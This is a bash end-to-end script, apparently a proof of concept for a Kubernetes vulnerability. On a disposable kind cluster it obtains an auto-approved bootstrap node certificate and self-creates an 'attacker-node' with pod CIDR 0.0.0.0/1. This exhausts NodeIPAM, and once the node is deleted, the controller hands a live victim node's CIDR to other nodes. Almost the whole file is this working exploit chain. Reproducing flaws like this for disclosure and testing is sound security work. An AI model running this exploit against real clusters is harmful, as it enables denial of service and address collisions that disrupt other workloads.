#!/usr/bin/env bash
set -Eeuo pipefail

ROOT="$(cd "$(dirname "$0")" && pwd)"
OUT_DIR="$ROOT/e2e-artifacts"
CLUSTER_NAME="nodecidr-e2e"
K8S_VERSION="v1.38.0"
CP_CONTAINER="nodecidr-e2e-control-plane"
KCM_POD="kube-controller-manager-nodecidr-e2e-control-plane"
CSR_NAME="nodecidr-bootstrap-e2e"
NODE_NAME="attacker-node"
KIND_CREATED=0
SECRET_DIR="$(mktemp -d)"
mkdir -p "$OUT_DIR"

need() { command -v "$1" >/dev/null 2>&1 || { echo "Missing command: $1" >&2; exit 2; }; }
for c in kind kubectl docker curl jq openssl python3 base64; do need "$c"; done

collect_logs() {
  set +e
  if (( KIND_CREATED )); then
    kubectl get nodes -o json > "$OUT_DIR/nodes-final.json" 2>&1
    kubectl get nodes -o wide > "$OUT_DIR/nodes-final.txt" 2>&1
    kubectl get csr -o json > "$OUT_DIR/csrs-final.json" 2>&1
    kubectl get events -A --sort-by=.lastTimestamp > "$OUT_DIR/events-final.txt" 2>&1
    kubectl -n kube-system logs "$KCM_POD" --since=45m > "$OUT_DIR/kube-controller-manager.log" 2>&1
    docker exec "$CP_CONTAINER" cat /etc/kubernetes/manifests/kube-apiserver.yaml > "$OUT_DIR/kube-apiserver-manifest.yaml" 2>&1
    docker exec "$CP_CONTAINER" cat /etc/kubernetes/manifests/kube-controller-manager.yaml > "$OUT_DIR/kube-controller-manager-manifest.yaml" 2>&1
    kind export logs "$OUT_DIR/kind-logs" --name "$CLUSTER_NAME" > "$OUT_DIR/kind-export.log" 2>&1
  fi
}
cleanup() {
  rc=$?
  collect_logs
  if (( KIND_CREATED )); then kind delete cluster --name "$CLUSTER_NAME" > "$OUT_DIR/kind-delete.log" 2>&1 || true; fi
  rm -rf "$SECRET_DIR"
  echo "E2E exit code: $rc" | tee "$OUT_DIR/exit-status.txt"
  exit "$rc"
}
trap cleanup EXIT

if kind get clusters 2>/dev/null | grep -Fxq "$CLUSTER_NAME"; then
  echo "Refusing to reuse existing cluster $CLUSTER_NAME" >&2
  exit 2
fi

kind create cluster --name "$CLUSTER_NAME" --image kindest/node:v1.38.0 --config "$ROOT/kind-config.yaml" --wait 240s
KIND_CREATED=1
kubectl cluster-info
kubectl version -o json > "$OUT_DIR/kubernetes-version.json"
SERVER_VERSION="$(jq -r '.serverVersion.gitVersion // empty' "$OUT_DIR/kubernetes-version.json")"
test "$SERVER_VERSION" = "$K8S_VERSION"
kubectl get nodes -o json > "$OUT_DIR/nodes-initial.json"

API_SERVER="$(kubectl config view --minify -o jsonpath='{.clusters[0].cluster.server}')"
CA_CERT="$OUT_DIR/cluster-ca.crt"
docker exec "$CP_CONTAINER" cat /etc/kubernetes/pki/ca.crt > "$CA_CERT"

kubectl get clusterrolebinding kubeadm:node-autoapprove-bootstrap -o json > "$OUT_DIR/bootstrap-autoapprove-binding.json"
jq -e '.subjects[]? | select(.kind == "Group" and .name == "system:bootstrappers:kubeadm:default-node-token")' \
  "$OUT_DIR/bootstrap-autoapprove-binding.json" >/dev/null

VICTIM_NODE="nodecidr-e2e-control-plane"
WAITED=0
VICTIM_CIDR=""
while (( WAITED < 120 )); do
  VICTIM_CIDR="$(kubectl get node "$VICTIM_NODE" -o jsonpath='{.spec.podCIDR}' 2>/dev/null || true)"
  [[ -n "$VICTIM_CIDR" ]] && break
  sleep 2
  WAITED=$((WAITED + 2))
done
test -n "$VICTIM_CIDR"
echo "$VICTIM_CIDR" > "$OUT_DIR/initial-victim-cidr.txt"

# Use a genuine kubeadm bootstrap token. It is never written to artifacts.
TOKEN="$(docker exec "$CP_CONTAINER" kubeadm token create --ttl 15m --groups system:bootstrappers:kubeadm:default-node-token)"
test -n "$TOKEN"
echo "BOOTSTRAP_TOKEN_CREATED=yes" > "$OUT_DIR/bootstrap-token-summary.txt"

openssl req -new -newkey rsa:2048 -nodes \
  -keyout "$SECRET_DIR/node-client.key" \
  -out "$SECRET_DIR/node-client.csr" \
  -subj "/CN=system:node:attacker-node/O=system:nodes" >/dev/null 2>&1
openssl req -in "$SECRET_DIR/node-client.csr" -noout -subject > "$OUT_DIR/node-csr-subject.txt"
CSR_B64="$(base64 -w0 "$SECRET_DIR/node-client.csr")"
jq -n --arg name "$CSR_NAME" --arg request "$CSR_B64" '{
  apiVersion:"certificates.k8s.io/v1",
  kind:"CertificateSigningRequest",
  metadata:{name:$name},
  spec:{
    request:$request,
    signerName:"kubernetes.io/kube-apiserver-client-kubelet",
    usages:["digital signature","key encipherment","client auth"]
  }
}' > "$OUT_DIR/node-client-csr.json"

# Build a fresh kubeconfig containing ONLY the bootstrap bearer token.
# Do not inherit the runner's default admin client certificate from kind.
BOOTSTRAP_KUBECONFIG="$SECRET_DIR/bootstrap.kubeconfig"
kubectl config --kubeconfig="$BOOTSTRAP_KUBECONFIG" set-cluster nodecidr-e2e \
  --server="$API_SERVER" --certificate-authority="$CA_CERT" --embed-certs=true >/dev/null
kubectl config --kubeconfig="$BOOTSTRAP_KUBECONFIG" set-credentials bootstrap --token="$TOKEN" >/dev/null
kubectl config --kubeconfig="$BOOTSTRAP_KUBECONFIG" set-context bootstrap \
  --cluster=nodecidr-e2e --user=bootstrap >/dev/null
kubectl config --kubeconfig="$BOOTSTRAP_KUBECONFIG" use-context bootstrap >/dev/null

# Submit CSR as the bootstrap-token identity, not cluster-admin.
kubectl --kubeconfig="$BOOTSTRAP_KUBECONFIG" create -f "$OUT_DIR/node-client-csr.json" \
  > "$OUT_DIR/csr-create-result.txt"
echo "BOOTSTRAP_CSR_SUBMITTED=yes" > "$OUT_DIR/bootstrap-csr-summary.txt"

# Require Kubernetes to authenticate the request as a bootstrap token.
kubectl get csr "$CSR_NAME" -o json > "$OUT_DIR/csr-status.json"
CSR_USER="$(jq -r '.spec.username // empty' "$OUT_DIR/csr-status.json")"
CSR_GROUPS="$(jq -c '.spec.groups // []' "$OUT_DIR/csr-status.json")"
echo "$CSR_USER" > "$OUT_DIR/csr-authenticated-username.txt"
echo "$CSR_GROUPS" > "$OUT_DIR/csr-authenticated-groups.json"
[[ "$CSR_USER" == system:bootstrap:* ]]
jq -e '.spec.groups | index("system:bootstrappers") != null and index("system:bootstrappers:kubeadm:default-node-token") != null' \
  "$OUT_DIR/csr-status.json" >/dev/null

# Require the cluster's actual auto-approver and signer; no manual approval.
WAITED=0
CERT_B64=""
while (( WAITED < 120 )); do
  kubectl get csr "$CSR_NAME" -o json > "$OUT_DIR/csr-status.json"
  DENIED="$(jq '[.status.conditions[]? | select(.type == "Denied")] | length' "$OUT_DIR/csr-status.json")"
  APPROVED="$(jq '[.status.conditions[]? | select(.type == "Approved")] | length' "$OUT_DIR/csr-status.json")"
  CERT_B64="$(jq -r '.status.certificate // empty' "$OUT_DIR/csr-status.json")"
  test "$DENIED" -eq 0
  if (( APPROVED > 0 )) && [[ -n "$CERT_B64" ]]; then break; fi
  sleep 2
  WAITED=$((WAITED + 2))
done
test -n "$CERT_B64"
printf '%s' "$CERT_B64" | base64 -d > "$SECRET_DIR/node-client.crt"
openssl x509 -in "$SECRET_DIR/node-client.crt" -noout -subject -issuer -dates -nameopt RFC2253 \
  > "$OUT_DIR/node-client-certificate-summary.txt"
grep -F "CN=system:node:attacker-node" "$OUT_DIR/node-client-certificate-summary.txt" >/dev/null

cat > "$OUT_DIR/forbidden-node.json" <<'EOF'
{"apiVersion":"v1","kind":"Node","metadata":{"name":"forbidden-node"},"spec":{"podCIDR":"0.0.0.0/1","podCIDRs":["0.0.0.0/1"],"providerID":"e2e://attacker-controlled-provider-id"}}
EOF
FORBIDDEN_STATUS="$(curl --silent --show-error --connect-timeout 5 --max-time 30 \
  --cert "$SECRET_DIR/node-client.crt" --key "$SECRET_DIR/node-client.key" --cacert "$CA_CERT" \
  -H 'Content-Type: application/json' -X POST "$API_SERVER/api/v1/nodes" \
  --data-binary "@$OUT_DIR/forbidden-node.json" \
  --output "$OUT_DIR/forbidden-create-response.json" --write-out '%{http_code}')"
echo "$FORBIDDEN_STATUS" > "$OUT_DIR/forbidden-create-http-status.txt"
test "$FORBIDDEN_STATUS" = "403"

cat > "$OUT_DIR/attacker-node.json" <<'EOF'
{
  "apiVersion": "v1",
  "kind": "Node",
  "metadata": {"name": "attacker-node"},
  "spec": {
    "podCIDR": "0.0.0.0/1",
    "podCIDRs": ["0.0.0.0/1"],
    "providerID": "e2e://attacker-controlled-provider-id"
  }
}
EOF
CREATE_STATUS="$(curl --silent --show-error --connect-timeout 5 --max-time 30 \
  --cert "$SECRET_DIR/node-client.crt" --key "$SECRET_DIR/node-client.key" --cacert "$CA_CERT" \
  -H 'Content-Type: application/json' -X POST "$API_SERVER/api/v1/nodes" \
  --data-binary "@$OUT_DIR/attacker-node.json" \
  --output "$OUT_DIR/attacker-create-response.json" --write-out '%{http_code}')"
echo "$CREATE_STATUS" > "$OUT_DIR/attacker-create-http-status.txt"
test "$CREATE_STATUS" = "201"
kubectl get node attacker-node -o json > "$OUT_DIR/attacker-node-persisted.json"
jq -e '.spec.podCIDR == "0.0.0.0/1" and .spec.podCIDRs == ["0.0.0.0/1"] and .spec.providerID == "e2e://attacker-controlled-provider-id"' \
  "$OUT_DIR/attacker-node-persisted.json" >/dev/null
echo "NODE_SELF_CREATE_AND_FIELD_PERSISTENCE=PASS" > "$OUT_DIR/node-create-summary.txt"

cat <<'EOF' | kubectl create -f -
apiVersion: v1
kind: Node
metadata:
  name: blocked-node
EOF
sleep 30
BLOCKED_CIDR="$(kubectl get node blocked-node -o jsonpath='{.spec.podCIDR}' 2>/dev/null || true)"
printf '%s' "$BLOCKED_CIDR" > "$OUT_DIR/blocked-node-cidr-before-delete.txt"
kubectl -n kube-system logs "$KCM_POD" --since=15m > "$OUT_DIR/kcm-after-exhaustion.log" 2>&1 || true
test -z "$BLOCKED_CIDR"
echo "NODEIPAM_POOL_EXHAUSTION=OBSERVED" > "$OUT_DIR/nodeipam-exhaustion-summary.txt"

kubectl delete node attacker-node --wait=true
echo "ATTACK_NODE_DELETED=yes" > "$OUT_DIR/delete-summary.txt"

python3 - "$OUT_DIR/postdelete-nodes.yaml" <<'PY'
import sys
path=sys.argv[1]
with open(path,"w",encoding="utf-8") as f:
    for i in range(256):
        f.write("apiVersion: v1\nkind: Node\nmetadata:\n")
        f.write(f"  name: postdelete-{i:03d}\n")
        if i != 255:
            f.write("---\n")
PY
kubectl create -f "$OUT_DIR/postdelete-nodes.yaml" > "$OUT_DIR/postdelete-create-result.txt"

WAITED=0
ASSIGNED=0
while (( WAITED < 300 )); do
  kubectl get nodes -o json > "$OUT_DIR/nodes-postdelete-current.json"
  ASSIGNED="$(jq '[.items[] | select((.metadata.name == "blocked-node") or (.metadata.name | startswith("postdelete-"))) | select(.spec.podCIDR != null and .spec.podCIDR != "")] | length' "$OUT_DIR/nodes-postdelete-current.json")"
  echo "$ASSIGNED" > "$OUT_DIR/postdelete-assigned-count.txt"
  (( ASSIGNED >= 256 )) && break
  sleep 3
  WAITED=$((WAITED + 3))
done
kubectl get nodes -o json > "$OUT_DIR/nodes-postdelete-final.json"
python3 - "$OUT_DIR/nodes-postdelete-final.json" "$VICTIM_CIDR" "$VICTIM_NODE" <<'PY' | tee "$OUT_DIR/duplicate-analysis.txt"
import json,sys
from collections import defaultdict
path,victim,victim_node=sys.argv[1:4]
data=json.load(open(path,encoding="utf-8"))
owners=defaultdict(list)
for node in data.get("items",[]):
    cidr=(node.get("spec") or {}).get("podCIDR")
    if cidr: owners[cidr].append(node["metadata"]["name"])
print(f"VICTIM_NODE={victim_node}")
print(f"VICTIM_CIDR={victim}")
for cidr,names in sorted(owners.items()):
    if len(names)>1: print(f"DUPLICATE_CIDR={cidr} OWNERS={','.join(sorted(names))}")
victim_owners=owners.get(victim,[])
print(f"VICTIM_CIDR_OWNERS={','.join(sorted(victim_owners))}")
cohort=[n for n in data.get("items",[]) if n["metadata"]["name"]=="blocked-node" or n["metadata"]["name"].startswith("postdelete-")]
assigned=sum(1 for n in cohort if (n.get("spec") or {}).get("podCIDR"))
print(f"COHORT_ASSIGNED={assigned}")
if len(victim_owners)<2:
    print("FAIL: no duplicate of the still-live victim CIDR observed")
    sys.exit(1)
print("PASS: live NodeIPAM reissued a CIDR still owned by another live Node")
PY

{
  echo "KUBERNETES_VERSION=$SERVER_VERSION"
  echo "BOOTSTRAP_CSR_AUTOAPPROVED_AND_SIGNED=yes"
  echo "CROSS_NAME_NODE_CREATE_HTTP=$FORBIDDEN_STATUS"
  echo "SELF_NODE_CREATE_HTTP=$CREATE_STATUS"
  echo "ATTACKER_PODCIDR=0.0.0.0/1"
  echo "VICTIM_NODE=$VICTIM_NODE"
  echo "VICTIM_CIDR=$VICTIM_CIDR"
  echo "BLOCKED_NODE_CIDR_BEFORE_DELETE=<empty>"
  echo "POST_DELETE_COHORT_ASSIGNED=$ASSIGNED"
} | tee "$OUT_DIR/RESULT.txt"
echo "PASS: bootstrap CSR, Node self-CREATE, live NodeIPAM exhaustion, delete-time duplicate allocation."
